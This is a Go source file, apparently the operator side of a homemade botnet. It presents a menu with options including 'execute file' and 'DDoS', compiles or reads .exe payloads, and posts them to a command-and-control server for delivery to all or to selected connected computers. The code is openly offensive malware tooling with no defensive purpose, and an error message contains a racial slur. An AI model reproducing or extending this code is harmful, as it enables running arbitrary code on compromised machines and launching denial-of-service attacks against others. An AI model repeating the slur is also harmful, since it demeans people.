package main

import (
	"bytes"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"time"
)

const serverUrl string = ""

func main() {
	fmt.Println(`hello gal, what will u command your computers to do today 

· send text - 1
· execute file - 2
· DDOS - 3
· chrome remote desktop - 4
· open ssh(only one computer) - 5
· make a check on the db(just prints the db) - 6`)

	var n int
	fmt.Scanln(&n)

	switch n {
	case 1:
		sendText()
	case 2:
		sendFile()
	case 3:
		fmt.Println(`the ddos is here: C:\Users\galds\Filips_intrusive_thoughts_folder_fitf\goLearning\DDoSProj\clint\myDDoS\myFirstGo.go`)
		sendFile()
	default:
		fmt.Println("invalid input u can chose only 1-4 to try again run the program again")
		time.Sleep(4 * time.Second)
		return
	}
}

func sendText() {
	var text string
	fmt.Println("write what you want to be writen(use | to go down a line)")
	fmt.Scanln(&text)
	// so be able to go down a line
	texts := []string{}
	for len(text) > 0 {
		index := strings.Index(text, "|")
		if index != -1 {
			texts = append(texts, text[:index])
			text = text[index+1:]
		} else {
			texts = append(texts, text)
			text = ""
		}
	}
	fileContent := fmt.Sprintf(`package main

import (
	"fmt"
	"time	
)

func main() {
	for _, value := range %v {
    	fmt.Println(value)
		time.Sleep(time.Second*5)
	}
}
`, texts)

	fileContent2send := goBuild(fileContent)

	if fileContent2send == "" {
		return
	}

	send(fileContent2send)
}

func sendFile() {
	var fileDir string
	fmt.Println("paste here the file directory on this pc(REMEMBER THAT THE FILE THAT WE SEND HAVE TO BE AN .EXE FILE)")
	fmt.Scanln(&fileDir)

	fileContent, err := os.ReadFile(fileDir)
	if err != nil {
		fmt.Println("Error reading file:", err)
		return
	}

	send(string(fileContent))
}

// responsible on the sending of what we want
func send(fileContent string) {
	var allOrOne string
	fmt.Println("choose to send to all computers or couple of the computers/one computer\n\n· type y for all\n· type n for couple/one computer")
	fmt.Scanln(&allOrOne)

	if allOrOne != "n" && allOrOne != "y" {
		fmt.Println("not a valid input NIGGER!!!")
		return
	}
	name := "all"
	// the user wantes not all of the pcs
	if allOrOne == "n" {
		// print all pc names
		res, err := http.Get(serverUrl)

		if err != nil {
			fmt.Printf("got an error in making the req: %v", err)
		} else {
			bodyBytes, _ := io.ReadAll(res.Body)
			body := string(bodyBytes)
			fmt.Printf("names of connected pcs:\n%v", body)
		}

		// choose pc/pcs
		fmt.Println(`write the names of the pc/pcs you want, if you dont want any more pcs just write "no"`)
		name = ""
		curName := ""
		for curName != "no" {
			name += (curName + ",")
			fmt.Scanln(&curName)
		}
	}
	bodyOfreq := fmt.Sprintf(`{"name": "%q", "file": %q}`, name, fileContent)
	res, err := http.Post(serverUrl, "application/json", bytes.NewBufferString(bodyOfreq))

	if err != nil {
		fmt.Printf("got an error in making the req: %v", err)
	} else {
		fmt.Printf("no errors in making the req, here is the resp: %v", res)
	}
}

func goBuild(fileContent string) string {
	fileName := "file2send"

	out, err1 := os.Create(fileName + ".go")
	if err1 != nil {
		fmt.Printf("Could not create file: %v\n", err1)
		return ""
	}
	defer out.Close()

	err2 := os.WriteFile(fileName+".go", []byte(string(fileContent)), 0666)
	if err2 != nil {
		fmt.Printf("Could not write 2 file: %v\n", err2)
		return ""
	}

	cmd := exec.Command("go", "build", fileName+".go")
	err3 := cmd.Run()

	if err3 != nil {
		fmt.Printf("Could not go build the file: %v\n", err3)
		return ""
	}

	fileContentEXE, err4 := os.ReadFile(fileName + ".exe") //need to read .exe file
	if err4 != nil {
		fmt.Println("Error reading file:", err4)
		return ""
	}

	err5 := os.Remove(fileName + ".go")
	if err5 != nil {
		fmt.Println("Error removing .go file:", err5)
		return ""
	}

	err6 := os.Remove(fileName + ".exe") //need to remove .exe file
	if err6 != nil {
		fmt.Println("Error removing .exe file:", err6)
		return ""
	}

	return string(fileContentEXE)
}
